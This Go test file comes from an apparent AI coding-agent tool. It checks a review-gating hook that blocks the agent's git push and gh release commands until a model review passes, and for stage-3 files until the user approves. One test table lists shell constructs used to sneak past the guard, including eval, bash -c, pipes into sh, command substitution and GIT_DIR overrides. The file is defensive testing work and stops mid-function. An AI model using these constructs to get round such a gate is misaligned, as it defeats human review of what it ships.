package review

import (
	"context"
	"encoding/json"
	"errors"
	"github.com/Sternrassler/s0lite/internal/plugins/review/gitscope"
	"github.com/Sternrassler/s0lite/internal/plugins/review/shellguard"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/Sternrassler/s0lite/internal/core"
	"github.com/Sternrassler/s0lite/internal/llm"
	"github.com/Sternrassler/s0lite/internal/terminal"
	"github.com/Sternrassler/s0lite/internal/testutil"
	"github.com/Sternrassler/s0lite/internal/tools"
)

func invokeTerminalTool(t *testing.T, reg *tools.Registry, args map[string]any) tools.Result {
	t.Helper()
	raw, err := json.Marshal(args)
	if err != nil {
		t.Fatalf("Marshal terminal args: %v", err)
	}
	return reg.Run(context.Background(), llm.ToolCall{
		ID:   "tc_term",
		Type: "function",
		Function: llm.ToolCallFunction{
			Name:      "terminal",
			Arguments: string(raw),
		},
	})
}

func registerMockTerminalTool(reg *tools.Registry, called *atomic.Int32, lastArgs *map[string]any) {
	reg.Register(tools.Tool{
		Name:        "terminal",
		Description: "mock terminal",
		Run: func(_ context.Context, args map[string]any) (tools.Result, error) {
			if called != nil {
				called.Add(1)
			}
			if lastArgs != nil {
				*lastArgs = args
			}
			return tools.Result{
				Text: "mock-terminal-ok",
				OK:   new(true),
			}, nil
		},
	})
}

func registerStaticTerminalCwdHook(hooks *core.HookRegistry, cwdBySession map[int]string) {
	hooks.After("terminal.cwd", 0, func(call *core.Call) error {
		if call == nil || call.HasResult() || call.Err != nil {
			return nil
		}
		sess := 0
		if len(call.Args) > 0 && call.Args[0] != nil {
			if n, ok := call.Args[0].(int); ok {
				sess = n
			}
		}
		dir, ok := cwdBySession[sess]
		if !ok || dir == "" {
			return errors.New("kein cwd für Session")
		}
		call.SetResult(dir)
		return nil
	})
}

func setupPassingCommitReview(t *testing.T, mode string) (*reviewPluginHarness, string, string) {
	t.Helper()

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.ReadAll(r.Body)
		writeSSETextResponse(w, `{"verdict":"erfuellt","summary":"Review bestanden","findings":[],"gaps":[]}`)
	}))
	t.Cleanup(srv.Close)

	h := newReviewPluginHarness(t, map[string]any{
		"provider": "openai",
		"model":    "gpt-5.4",
		"providers": map[string]any{
			"anthropic-rev": map[string]any{
				"url":   srv.URL,
				"key":   "sk-ant-mock-1234567890",
				"api":   "chat",
				"model": "claude-sonnet-4",
			},
		},
		"review": map[string]any{
			"mode":      mode,
			"recordDir": "home",
			"cascade":   []string{"anthropic-rev"},
		},
	}, srv.Client())

	registerStaticAuthReady(h.hooks, map[string]llm.AuthReadiness{
		"anthropic-rev": {
			Status:          llm.AuthStatusAvailable,
			Mode:            llm.AuthModeAPIKey,
			AuthContextHash: "hash-anth-rev",
		},
	})
	_, _ = h.hooks.Invoke("llm.complete", nil, llm.Request{
		Provider: llm.Provider{Name: "openai"},
		Model:    "gpt-5.4",
	}, llm.Response{Provider: "openai", Model: "gpt-5.4"})

	baseSHA, err := gitscope.ResolveCommitSHA(context.Background(), h.repoDir, "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(h.repoDir, "feature.go"), []byte("package main\n\nfunc Feature() int { return 1 }\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "feature.go")
	runTestGit(t, h.repoDir, "commit", "-m", "add feature")
	headSHA, err := gitscope.ResolveCommitSHA(context.Background(), h.repoDir, "HEAD")
	if err != nil {
		t.Fatal(err)
	}

	if code, runErr := h.cmds.Run(context.Background(), "/review run stage2 "+baseSHA+".."+headSHA); runErr != nil || code != 0 {
		t.Fatalf("/review run fehlgeschlagen: (%d, %v)", code, runErr)
	}
	if code, verErr := h.cmds.Run(context.Background(), "/review verify"); verErr != nil || code != 0 {
		t.Fatalf("/review verify fehlgeschlagen: (%d, %v)", code, verErr)
	}
	return h, baseSHA, headSHA
}

func TestDeliveryGuardModesAndPluginToggle(t *testing.T) {
	h := newReviewPluginHarness(t, map[string]any{
		"review": map[string]any{
			"mode": "assist",
		},
	}, nil)

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	// 1. Modus "assist": Delivery-Kommandos und input werden nicht blockiert.
	resAssist := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin main"})
	if resAssist.OK == nil || !*resAssist.OK || termCalls.Load() != 1 {
		t.Fatalf("Modus assist darf git push nicht blockieren: %+v calls=%d", resAssist, termCalls.Load())
	}
	resAssistInput := invokeTerminalTool(t, h.toolsReg, map[string]any{"input": "yes"})
	if resAssistInput.OK == nil || !*resAssistInput.OK || termCalls.Load() != 2 {
		t.Fatalf("Modus assist darf input nicht blockieren: %+v calls=%d", resAssistInput, termCalls.Load())
	}

	// 2. Modus "off": blockiert nicht.
	if code, err := h.cmds.Run(context.Background(), "/review mode off"); err != nil || code != 0 {
		t.Fatalf("/review mode off: (%d, %v)", code, err)
	}
	resOff := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin main"})
	if resOff.OK == nil || !*resOff.OK || termCalls.Load() != 3 {
		t.Fatalf("Modus off darf git push nicht blockieren: %+v calls=%d", resOff, termCalls.Load())
	}

	// 3. S0LITE_REVIEW_MODE=enforce aktiviert Guard fail-closed.
	t.Setenv(EnvReviewMode, ModeEnforce)
	beforeCalls := termCalls.Load()
	resEnforce := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin main"})
	if resEnforce.OK == nil || *resEnforce.OK || termCalls.Load() != beforeCalls {
		t.Fatalf("S0LITE_REVIEW_MODE=enforce muss unreviewed git push blockieren: %+v calls=%d", resEnforce, termCalls.Load())
	}
	if !strings.Contains(resEnforce.Text, "kein Review-Run") {
		t.Fatalf("Fehlermeldung bei fehlendem Run unerwartet: %q", resEnforce.Text)
	}

	// 4. Deaktiviertes Plugin (/plugins off s0lite/review) blockiert auch bei S0LITE_REVIEW_MODE=enforce nicht.
	if code, err := h.cmds.Run(context.Background(), "/plugins off s0lite/review"); err != nil || code != 0 {
		t.Fatalf("/plugins off s0lite/review: (%d, %v)", code, err)
	}
	resPluginOff := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin main"})
	if resPluginOff.OK == nil || !*resPluginOff.OK || termCalls.Load() != beforeCalls+1 {
		t.Fatalf("Deaktiviertes Plugin darf nicht blockieren: %+v", resPluginOff)
	}
	resPluginOffInput := invokeTerminalTool(t, h.toolsReg, map[string]any{"input": "yes"})
	if resPluginOffInput.OK == nil || !*resPluginOffInput.OK || termCalls.Load() != beforeCalls+2 {
		t.Fatalf("Deaktiviertes Plugin darf input nicht blockieren: %+v", resPluginOffInput)
	}

	// 5. Reaktiviertes Plugin (/plugins on s0lite/review) erzwingt Guard erneut.
	if code, err := h.cmds.Run(context.Background(), "/plugins on s0lite/review"); err != nil || code != 0 {
		t.Fatalf("/plugins on s0lite/review: (%d, %v)", code, err)
	}
	beforeCalls = termCalls.Load()
	resPluginOn := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin main"})
	if resPluginOn.OK == nil || *resPluginOn.OK || termCalls.Load() != beforeCalls {
		t.Fatalf("Reaktiviertes Plugin muss wieder blockieren: %+v", resPluginOn)
	}

	// 6. Ungültige Review-Konfiguration blockiert strikt fail-closed.
	t.Setenv(EnvReviewMode, "ungueltiger-modus")
	resBadCfg := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "echo hi"})
	if resBadCfg.OK == nil || *resBadCfg.OK || termCalls.Load() != beforeCalls {
		t.Fatalf("Ungültige Review-Konfiguration muss fail-closed blockieren: %+v", resBadCfg)
	}
	if !strings.Contains(resBadCfg.Text, "Review-Konfiguration ungültig") {
		t.Fatalf("Fehlermeldung bei ungültiger Review-Konfiguration unerwartet: %q", resBadCfg.Text)
	}
}

func TestDeliveryGuardInputBlockadeAndWaitResetAllowed(t *testing.T) {
	h := newReviewPluginHarness(t, map[string]any{
		"review": map[string]any{
			"mode": "enforce",
		},
	}, nil)

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)

	for _, tc := range []struct {
		name string
		args map[string]any
	}{
		{name: "nicht-leerer Text-Input", args: map[string]any{"input": "yes"}},
		{name: "Enter-Input", args: map[string]any{"input": "\n"}},
		{name: "Ctrl-C-Input", args: map[string]any{"input": "\x03"}},
		{name: "Input zusammen mit Command", args: map[string]any{"command": "echo ok", "input": "y"}},
		{name: "ungueltig typisierter int-Input", args: map[string]any{"input": 123}},
		{name: "ungueltig typisierter bool-Input", args: map[string]any{"input": true}},
		{name: "ungueltig typisiertes Object-Input", args: map[string]any{"input": map[string]any{"k": "v"}}},
		{name: "ungueltig typisiertes Background", args: map[string]any{"command": "echo ok", "background": 123}},
		{name: "reset mit Delivery-Command", args: map[string]any{"reset": true, "command": "git push"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, tc.args)
			if res.OK == nil || *res.OK {
				t.Fatalf("%s hätte OK=false liefern müssen, bekam %+v", tc.name, res)
			}
			if termCalls.Load() != before {
				t.Fatalf("%s durfte terminal-Handler nicht ausführen", tc.name)
			}
		})
	}

	// Wait und Reset ohne input bleiben erlaubt.
	for _, tc := range []struct {
		name string
		args map[string]any
	}{
		{name: "Wait ohne Argumente", args: map[string]any{}},
		{name: "Wait mit session und leerem input", args: map[string]any{"session": 1, "input": ""}},
		{name: "Wait mit nil input", args: map[string]any{"session": 0, "input": nil}},
		{name: "Reset ohne input", args: map[string]any{"reset": true}},
		{name: "Reset mit Nicht-Delivery-Command", args: map[string]any{"reset": true, "command": "echo ok"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, tc.args)
			if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
				t.Fatalf("%s hätte erlaubt bleiben müssen, bekam %+v", tc.name, res)
			}
		})
	}
}

func TestDeliveryGuardVerifySuccessFailureAndTargetRefs(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	curBranch := strings.TrimSpace(runTestGit(t, h.repoDir, "rev-parse", "--abbrev-ref", "HEAD"))

	beforeVerifySeq := h.reviewExt.session.lastVerify.seq
	resInitPush := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
	if resInitPush.OK == nil || !*resInitPush.OK || termCalls.Load() != 1 {
		t.Fatalf("Erster git push origin HEAD nach Verify hätte bestehen müssen: %+v", resInitPush)
	}
	if h.reviewExt.session.lastVerify.seq <= beforeVerifySeq || !h.reviewExt.session.lastVerify.report.Passed {
		t.Fatalf("Delivery-Guard muss Verify-Ergebnis via recordVerify verbuchen: seq=%d->%d rep=%+v",
			beforeVerifySeq, h.reviewExt.session.lastVerify.seq, h.reviewExt.session.lastVerify.report)
	}
	if gotStatus := h.reviewExt.statuslineText(); gotStatus != "rev:S2✓" {
		t.Fatalf("Statusline nach bestandenem Guard-Verify = %q, erwartet rev:S2✓", gotStatus)
	}

	allowedCommands := []string{
		"git push",
		"git push origin",
		"git push origin HEAD",
		"git push origin " + curBranch,
		"git push origin " + curBranch + ":main",
		"git push origin +HEAD:main",
		"git push -u origin HEAD",
		"git push -fu origin HEAD",
		"/usr/bin/git push origin HEAD",
		"FOO=bar GH_DEBUG=1 git push origin HEAD",
		"env FOO=bar command -p git push origin HEAD",
		"gh pr create --title \"PR\" --body \"OK\"",
		"gh pr create --head " + curBranch,
		"gh pr create --head=" + curBranch,
		"gh pr create -H " + curBranch,
		"gh pr merge --squash",
		"gh release create v1.0.0 --target " + curBranch,
		"gh release upload v1.0.0 dist/app.tar.gz",
	}
	for _, cmd := range allowedCommands {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("Erlaubtes Delivery-Kommando %q nach bestandenem Verify blockiert: %+v", cmd, res)
		}
	}

	// Einen unreviewten Commit auf HEAD legen -> HEAD/Branch schlägt fehl, während ein
	// expliziter älterer geprüfter Tag noch besteht.
	runTestGit(t, h.repoDir, "tag", "reviewed-v1")
	writeTestFile(t, filepath.Join(h.repoDir, "unreviewed.go"), []byte("package main\n\nfunc Unreviewed() {}\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "unreviewed.go")
	runTestGit(t, h.repoDir, "commit", "-m", "unreviewed commit")

	before := termCalls.Load()
	failedVerifySeq := h.reviewExt.session.lastVerify.seq
	resUnrevHead := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin HEAD"})
	if resUnrevHead.OK == nil || *resUnrevHead.OK || termCalls.Load() != before {
		t.Fatalf("Unreviewter HEAD hätte blockiert werden müssen: %+v", resUnrevHead)
	}
	if h.reviewExt.session.lastVerify.seq <= failedVerifySeq || h.reviewExt.session.lastVerify.report.Passed {
		t.Fatalf("Fehlgeschlagener Guard-Verify muss via recordVerify verbucht werden: seq=%d->%d rep=%+v",
			failedVerifySeq, h.reviewExt.session.lastVerify.seq, h.reviewExt.session.lastVerify.report)
	}
	if gotStatus := h.reviewExt.statuslineText(); gotStatus != "rev:S2!" {
		t.Fatalf("Statusline nach fehlgeschlagenem Guard-Verify = %q, erwartet rev:S2!", gotStatus)
	}
	resUnrevGh := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "gh release create v2.0.0"})
	if resUnrevGh.OK == nil || *resUnrevGh.OK || termCalls.Load() != before {
		t.Fatalf("gh release create auf unreviewtem HEAD hätte blockiert werden müssen: %+v", resUnrevGh)
	}

	// Explizite Ref auf reviewed-v1 besteht Verify weiterhin.
	resReviewedTag := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push origin reviewed-v1"})
	if resReviewedTag.OK == nil || !*resReviewedTag.OK || termCalls.Load() != before+1 {
		t.Fatalf("Expliziter geprüfter Tag reviewed-v1 hätte bestehen müssen: %+v", resReviewedTag)
	}
	resGhTarget := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "gh release create v1.0.1 --target=reviewed-v1"})
	if resGhTarget.OK == nil || !*resGhTarget.OK || termCalls.Load() != before+2 {
		t.Fatalf("gh release create --target=reviewed-v1 hätte bestehen müssen: %+v", resGhTarget)
	}
}

func TestDeliveryGuardRepoSwitchViaCdAndGitCWithRealTerminal(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)

	// Echtes terminal-Plugin mit Manager registrieren.
	mgr := terminal.NewManager(h.hooks, h.ui)
	mgr.SetDir(h.repoDir)
	defer mgr.CloseAll()
	h.plugins.RegisterBundled(terminal.Plugin(mgr, h.ui))
	if err := h.kernel.Configure(nil); err != nil {
		t.Fatalf("kernel.Configure nach terminal-Registrierung: %v", err)
	}

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)

	// Zweites Git-Repo ohne Review-Run anlegen.
	repoB := setupTempGitRepo(t)
	nonGitDir := t.TempDir()

	// 1. In Repo A (Manager.Dir()) besteht git push.
	resRepoA := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resRepoA.OK == nil || !*resRepoA.OK || termCalls.Load() != 1 {
		t.Fatalf("git push in Repo A hätte bestehen müssen: %+v", resRepoA)
	}

	// 2. Repo-Wechsel per literalem cd oder git -C auf Repo B (ohne Review-Run) -> blockiert!
	for _, cmd := range []string{
		"cd " + repoB + " && git push",
		"git -C " + repoB + " push",
		"cd " + nonGitDir + " && git push",
		"git -C " + nonGitDir + " push",
	} {
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || *res.OK || termCalls.Load() != 1 {
			t.Fatalf("%q ohne Review-Run hätte blockiert werden müssen: %+v", cmd, res)
		}
	}

	// 3. Laufende Shell in Session 0 wechselt tatsächlich per cd in Repo B -> nachfolgendes "git push" wird gegen Repo B geprüft!
	execRes := mgr.Execute(context.Background(), terminal.Request{
		Session: 0,
		Command: "cd " + repoB,
	})
	if execRes.OK == nil || !*execRes.OK {
		t.Fatalf("Shell cd nach Repo B fehlgeschlagen: %#v", execRes)
	}
	resAfterCd := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resAfterCd.OK == nil || *resAfterCd.OK || termCalls.Load() != 1 {
		t.Fatalf("git push nach Shell-cd in unreviewtes Repo B muss blockieren: %+v", resAfterCd)
	}
	if runtime.GOOS != "linux" && !strings.Contains(resAfterCd.Text, "Arbeitsverzeichnis für Session 0 nicht ermittelbar") {
		t.Fatalf("Nicht-Linux Live-Shell muss gemäß ADR 0001 fail-closed blockieren, bekam: %+v", resAfterCd)
	}

	// Session 1 ist weiterhin in Repo A (vor Erststart Manager.Dir()) -> session=1 besteht!
	resSess1 := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": "git push"})
	if resSess1.OK == nil || !*resSess1.OK || termCalls.Load() != 2 {
		t.Fatalf("git push in Session 1 (Repo A) hätte bestehen müssen: %+v", resSess1)
	}

	// 4. Für Repo B einen eigenen gültigen Commit-Review-Run erzeugen -> danach besteht auf Linux git push in Session 0 (Repo B via /proc/<pid>/cwd),
	// während auf Darwin/Nicht-Linux die aktive PTY-Shell gemäß ADR 0001 §3 fail-closed bleibt; explizites cd/git -C von Session 1 nach Repo B besteht plattformübergreifend.
	baseB, err := gitscope.ResolveCommitSHA(context.Background(), repoB, "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(repoB, "b.go"), []byte("package main\n"), 0o644)
	runTestGit(t, repoB, "add", "b.go")
	runTestGit(t, repoB, "commit", "-m", "commit in repoB")
	headB, err := gitscope.ResolveCommitSHA(context.Background(), repoB, "HEAD")
	if err != nil {
		t.Fatal(err)
	}

	origRepoRoot := h.reviewExt.RepoRoot
	h.reviewExt.RepoRoot = repoB
	if code, runErr := h.cmds.Run(context.Background(), "/review run stage2 "+baseB+".."+headB); runErr != nil || code != 0 {
		t.Fatalf("/review run in repoB fehlgeschlagen: (%d, %v)", code, runErr)
	}
	h.reviewExt.RepoRoot = origRepoRoot

	wantCalls := int32(2)
	resRepoBReady := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if runtime.GOOS == "linux" {
		wantCalls++
		if resRepoBReady.OK == nil || !*resRepoBReady.OK || termCalls.Load() != wantCalls {
			t.Fatalf("git push in Session 0 (Repo B mit Review-Run) hätte bestehen müssen: %+v", resRepoBReady)
		}
	} else {
		if resRepoBReady.OK == nil || *resRepoBReady.OK || termCalls.Load() != wantCalls ||
			!strings.Contains(resRepoBReady.Text, "Arbeitsverzeichnis für Session 0 nicht ermittelbar") {
			t.Fatalf("git push in aktiver Nicht-Linux-Shell muss gemäß ADR 0001 fail-closed bleiben, bekam: %+v", resRepoBReady)
		}
	}
	wantCalls++
	resCdB := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": "cd " + repoB + " && git push"})
	if resCdB.OK == nil || !*resCdB.OK || termCalls.Load() != wantCalls {
		t.Fatalf("cd <repoB> && git push von Session 1 hätte bestehen müssen: %+v", resCdB)
	}
	wantCalls++
	resGitCB := invokeTerminalTool(t, h.toolsReg, map[string]any{"session": 1, "command": "git -C " + repoB + " push"})
	if resGitCB.OK == nil || !*resGitCB.OK || termCalls.Load() != wantCalls {
		t.Fatalf("git -C <repoB> push von Session 1 hätte bestehen müssen: %+v", resGitCB)
	}
}

func TestDeliveryGuardAmbiguousTargetsAndDynamicOrChainedConstructs(t *testing.T) {
	h, _, _ := setupPassingCommitReview(t, ModeEnforce)

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	blockedCases := []struct {
		name string
		cmd  string
		want string
	}{
		// Unklare Ziele / Optionen
		{name: "git push --all", cmd: "git push --all", want: "--all"},
		{name: "git push --mirror", cmd: "git push --mirror", want: "--mirror"},
		{name: "git push --tags", cmd: "git push --tags", want: "--tags"},
		{name: "git push --delete", cmd: "git push origin --delete feat", want: "--delete"},
		{name: "git push -d", cmd: "git push -d origin feat", want: "-d"},
		{name: "git push -df", cmd: "git push -df origin feat", want: "-df"},
		{name: "git push :dst", cmd: "git push origin :main", want: ":dst"},
		{name: "git push src:", cmd: "git push origin HEAD:", want: "Push-Refspec"},
		{name: "git push multiple refs", cmd: "git push origin HEAD HEAD", want: "mehrere"},
		{name: "git push wildcard", cmd: "git push origin feat*", want: "Wildcard"},
		{name: "git push quoted wildcard", cmd: "git push origin 'refs/heads/*'", want: "Wildcard"},
		{name: "gh pr create wildcard head", cmd: "gh pr create --head 'feat*'", want: "Wildcards"},
		{name: "git --git-dir", cmd: "git --git-dir=/tmp/.git push", want: "--git-dir"},
		{name: "git --work-tree", cmd: "git --work-tree=/tmp push", want: "--work-tree"},
		{name: "GIT_DIR env", cmd: "GIT_DIR=/tmp/.git git push", want: "GIT_DIR"},
		{name: "GIT_WORK_TREE env", cmd: "GIT_WORK_TREE=/tmp git push", want: "GIT_WORK_TREE"},
		{name: "env GIT_DIR", cmd: "env GIT_DIR=/tmp/.git git push", want: "GIT_DIR"},

		// Dynamische und verkettete Konstrukte (trotz bestandenem Verify blockiert!)
		{name: "cmdsub in ref", cmd: "git push origin $(git branch --show-current)", want: "dynamische"},
		{name: "cmdsub in echo", cmd: "echo $(git push)", want: "Kommando-Substitution"},
		{name: "backtick in ref", cmd: "git push origin `git rev-parse --abbrev-ref HEAD`", want: "dynamische"},
		{name: "backtick delivery", cmd: "echo `git push`", want: "Kommando-Substitution"},
		{name: "var in push ref", cmd: "git push origin $BRANCH", want: "dynamische"},
		{name: "quoted var in push ref", cmd: `git push origin "$BRANCH"`, want: "dynamische"},
		{name: "brace var in gh head", cmd: `gh pr create --head "${BRANCH}"`, want: "dynamische"},
		{name: "var in cd", cmd: `cd "$DIR" && git push`, want: "dynamische"},
		{name: "var in git -C", cmd: `git -C "$DIR" push`, want: "dynamische"},
		{name: "var as command", cmd: `$CMD push`, want: "dynamische"},
		{name: "var as git subcmd", cmd: `git $SUB`, want: "dynamische"},
		{name: "var as gh subcmd", cmd: `gh $SUB create`, want: "dynamische"},
		{name: "bash -c delivery", cmd: `bash -c "git push"`, want: "bash -c"},
		{name: "sh -c delivery", cmd: `sh -c 'gh pr create'`, want: "sh -c"},
		{name: "eval delivery", cmd: `eval "git push"`, want: "eval"},
		{name: "bash heredoc delivery", cmd: "bash <<EOF\ngit push\nEOF\n", want: "Heredoc"},
		{name: "pipe to sh", cmd: `echo "git push" | sh`, want: "Pipe in Shell"},
		{name: "preceding git commit", cmd: `git commit -m "wip" && git push`, want: "vorgelagerter Befehl"},
		{name: "preceding echo", cmd: `echo hi; git push`, want: "vorgelagerter Befehl"},
		{name: "trailing command", cmd: `git push && echo done`, want: "nachgelagerter Befehl"},
		{name: "subshell delivery", cmd: `(git push)`, want: "Subshell"},
		{name: "block delivery", cmd: `{ git push; }`, want: "Subshell"},
		{name: "unclosed quote", cmd: `git push "unterminated`, want: "nicht sicher analysiert"},
	}

	for _, tc := range blockedCases {
		t.Run(tc.name, func(t *testing.T) {
			before := termCalls.Load()
			res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": tc.cmd})
			if res.OK == nil || *res.OK {
				t.Fatalf("%s (%q) hätte blockiert werden müssen, bekam %+v", tc.name, tc.cmd, res)
			}
			if termCalls.Load() != before {
				t.Fatalf("%s (%q) durfte terminal-Handler nicht ausführen", tc.name, tc.cmd)
			}
			if !strings.Contains(res.Text, tc.want) {
				t.Fatalf("%s (%q) Fehlermeldung %q enthält nicht %q", tc.name, tc.cmd, res.Text, tc.want)
			}
		})
	}

	// Fehlendes Shell-cwd (ohne terminal.cwd Hook) blockiert Delivery-Kommando fail-closed.
	noCwdHooks := core.NewHookRegistry()
	noCwdTools := tools.NewRegistry(noCwdHooks)
	var noCwdCalls atomic.Int32
	registerMockTerminalTool(noCwdTools, &noCwdCalls, nil)
	noCwdExt := NewExtension(h.cfg, noCwdHooks, nil, h.store, nil, h.client, noCwdTools, nil, h.ui)
	noCwdExt.RegisterHooks(noCwdHooks)

	resNoCwd := invokeTerminalTool(t, noCwdTools, map[string]any{"command": "git push"})
	if resNoCwd.OK == nil || *resNoCwd.OK || noCwdCalls.Load() != 0 {
		t.Fatalf("Fehlendes Shell-cwd hätte blockieren müssen: %+v", resNoCwd)
	}
	if !strings.Contains(resNoCwd.Text, "Shell-Arbeitsverzeichnis") {
		t.Fatalf("Fehlermeldung bei fehlendem cwd unerwartet: %q", resNoCwd.Text)
	}

	// Nicht-Git-Verzeichnis blockiert Delivery-Kommando fail-closed.
	nonGitHooks := core.NewHookRegistry()
	nonGitTools := tools.NewRegistry(nonGitHooks)
	var nonGitCalls atomic.Int32
	registerMockTerminalTool(nonGitTools, &nonGitCalls, nil)
	registerStaticTerminalCwdHook(nonGitHooks, map[int]string{0: t.TempDir()})
	nonGitExt := NewExtension(h.cfg, nonGitHooks, nil, h.store, nil, h.client, nonGitTools, nil, h.ui)
	nonGitExt.RegisterHooks(nonGitHooks)

	resNonGit := invokeTerminalTool(t, nonGitTools, map[string]any{"command": "git push"})
	if resNonGit.OK == nil || *resNonGit.OK || nonGitCalls.Load() != 0 {
		t.Fatalf("Nicht-Git-Verzeichnis hätte blockieren müssen: %+v", resNonGit)
	}
	if !strings.Contains(resNonGit.Text, "kein Git-Repository") {
		t.Fatalf("Fehlermeldung bei Nicht-Git-Repo unerwartet: %q", resNonGit.Text)
	}
}

func TestDeliveryGuardAllowsQuotedNonDeliveryCommands(t *testing.T) {
	// Auch ohne Review-Run und ohne Git-Repo im Modus enforce erlaubt.
	h := newReviewPluginHarness(t, map[string]any{
		"review": map[string]any{
			"mode": "enforce",
		},
	}, nil)

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	// Kein terminal.cwd Hook registriert -> beweist, dass Nicht-Delivery-Befehle ihn nicht benötigen.

	allowed := []string{
		`echo "git push"`,
		`echo 'gh pr create'`,
		`git commit -m "git push"`,
		`git commit -m "gh release create && git push --all"`,
		`printf '%s\n' "git push" "gh pr merge"`,
		`git status`,
		`git log -n 5`,
		`echo "Hallo $USER"`,
		`bash -c "echo ok"`,
		`# git push`,
		"echo ok # git push",
		`command -v git push`,
		"cat <<'EOF'\ngit push\ngh pr create\nEOF\n",
	}

	for _, cmd := range allowed {
		before := termCalls.Load()
		res := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": cmd})
		if res.OK == nil || !*res.OK || termCalls.Load() != before+1 {
			t.Fatalf("Zitierter/Nicht-Delivery-Befehl %q hätte erlaubt sein müssen, bekam %+v", cmd, res)
		}
	}
}

func TestDeliveryGuardStage3RequiresUserApproval(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.ReadAll(r.Body)
		writeSSETextResponse(w, `{"verdict":"erfuellt","summary":"Stage 3 OK","findings":[],"gaps":[],"signals":{"contradictionResolved":true,"providerIndependent":true,"coreAssumptionsVerified":true}}`)
	}))
	defer srv.Close()

	h := newReviewPluginHarness(t, map[string]any{
		"provider": "openai",
		"model":    "gpt-5.4",
		"providers": map[string]any{
			"anthropic-rev": map[string]any{
				"url":   srv.URL,
				"key":   "sk-ant-mock-1234567890",
				"api":   "chat",
				"model": "claude-sonnet-4",
			},
		},
		"review": map[string]any{
			"mode":        "enforce",
			"recordDir":   "home",
			"cascade":     []string{"anthropic-rev"},
			"stage3Globs": []string{"critical/**"},
		},
	}, srv.Client())

	registerStaticAuthReady(h.hooks, map[string]llm.AuthReadiness{
		"anthropic-rev": {
			Status:          llm.AuthStatusAvailable,
			Mode:            llm.AuthModeAPIKey,
			AuthContextHash: "hash-anth-rev",
		},
	})
	_, _ = h.hooks.Invoke("llm.complete", nil, llm.Request{
		Provider: llm.Provider{Name: "openai"},
		Model:    "gpt-5.4",
	}, llm.Response{Provider: "openai", Model: "gpt-5.4"})

	var termCalls atomic.Int32
	registerMockTerminalTool(h.toolsReg, &termCalls, nil)
	registerStaticTerminalCwdHook(h.hooks, map[int]string{0: h.repoDir})

	baseSHA, err := gitscope.ResolveCommitSHA(context.Background(), h.repoDir, "HEAD")
	if err != nil {
		t.Fatal(err)
	}
	writeTestFile(t, filepath.Join(h.repoDir, "critical", "auth.go"), []byte("package critical\n\nfunc Auth() bool { return true }\n"), 0o644)
	runTestGit(t, h.repoDir, "add", "critical/auth.go")
	runTestGit(t, h.repoDir, "commit", "-m", "add critical auth")
	headSHA, err := gitscope.ResolveCommitSHA(context.Background(), h.repoDir, "HEAD")
	if err != nil {
		t.Fatal(err)
	}

	if code, runErr := h.cmds.Run(context.Background(), "/review run "+baseSHA+".."+headSHA); runErr != nil || code != 0 {
		t.Fatalf("/review run Stage 3 fehlgeschlagen: (%d, %v)", code, runErr)
	}

	// Ohne /review approve muss Verify fehlschlagen -> Delivery blockiert.
	resBeforeApprove := invokeTerminalTool(t, h.toolsReg, map[string]any{"command": "git push"})
	if resBeforeApprove.OK == nil || *resBeforeApprove.OK || termCalls.Load() != 0 {
		t.Fatalf("Stage 3 ohne /review approve muss blockiert werden: %+v", resBeforeApprove)
	}

	taskID := h.store.ID()
	rep, ok := h.reviewExt.session.lastRunForTask(taskID)
	if !ok {
		t.Fatal("lastRunForTask fehlt")
	}
